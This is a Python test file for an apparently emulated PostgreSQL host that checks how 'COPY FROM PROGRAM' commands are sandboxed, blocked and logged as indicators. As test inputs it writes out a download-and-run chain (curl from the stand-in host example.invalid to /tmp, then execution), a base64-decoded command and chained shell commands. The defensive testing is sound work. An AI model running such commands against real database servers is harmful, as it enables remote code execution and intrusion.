import base64

import postgres_host as host


def execute(catalog, sql):
    return host.statement(sql, catalog, idle=True, base_relation=lambda name: name == "customers")


def test_copy_records_follow_the_session_overlay():
    for name in ("SampleWorker", "different-job"):
        active, fresh = {}, {}
        for catalog in (active, fresh):
            assert execute(catalog, "CREATE TABLE output (line TEXT)").command == "create_table"
        assert execute(active, f"COPY output FROM PROGRAM 'pgrep {name}'").affected_rows == 0
        assert execute(active, f"COPY output FROM PROGRAM 'curl -s -o /tmp/{name} https://example.invalid/artifact'").affected_rows == 0
        assert execute(active, f"COPY output FROM PROGRAM '/tmp/{name}'").affected_rows == 0
        assert execute(active, f"COPY output FROM PROGRAM 'pgrep {name}'").affected_rows == 1
        assert execute(active, "SELECT * FROM output").rows == [{"line": "30000"}]
        assert execute(fresh, f"COPY output FROM PROGRAM 'pgrep {name}'").affected_rows == 0
        assert execute(fresh, "SELECT * FROM output").rows == []


def test_inert_analysis_rejects_unknown_content_and_copy_forms():
    catalog = {}
    assert execute(catalog, "CREATE TABLE customers (line TEXT)").sqlstate == "42P07"
    execute(catalog, "CREATE TABLE output (line TEXT)")
    token = base64.b64encode(b"a benign note at /tmp/Example").decode()
    result = execute(catalog, f"COPY output FROM PROGRAM 'echo {token} | base64 -d'")
    assert result.mode == "block" and result.host_operation["encoding"] == "base64"
    assert any(item["value"] == "/tmp/Example" and item["provenance"] == "extracted"
               for item in result.host_operation["indicators"])
    for sql in ("COPY output TO PROGRAM 'hostname'", "COPY output FROM PROGRAM 'hostname'; SELECT 1",
                "COPY output FROM PROGRAM 'hostname && id'", "COPY output FROM PROGRAM '/tmp/Unknown'"):
        assert execute(catalog, sql).mode == "block"
    assert execute(catalog, "SELECT * FROM output").rows == []


def test_unsupported_download_retains_indicators_and_does_not_create_a_file():
    catalog = {}
    execute(catalog, "CREATE TABLE output (line TEXT)")
    result = execute(catalog, "COPY output FROM PROGRAM 'curl --retry 1 -o /tmp/Other https://example.invalid:8443/file'")
    assert result.sqlstate == "0A000"
    assert result.host_operation["outcome"] == "unsupported"
    assert {item["type"] for item in result.host_operation["indicators"]} >= {"domain", "port", "destination", "option"}
    assert execute(catalog, "COPY output FROM PROGRAM 'stat /tmp/Other'").sqlstate == "58P01"
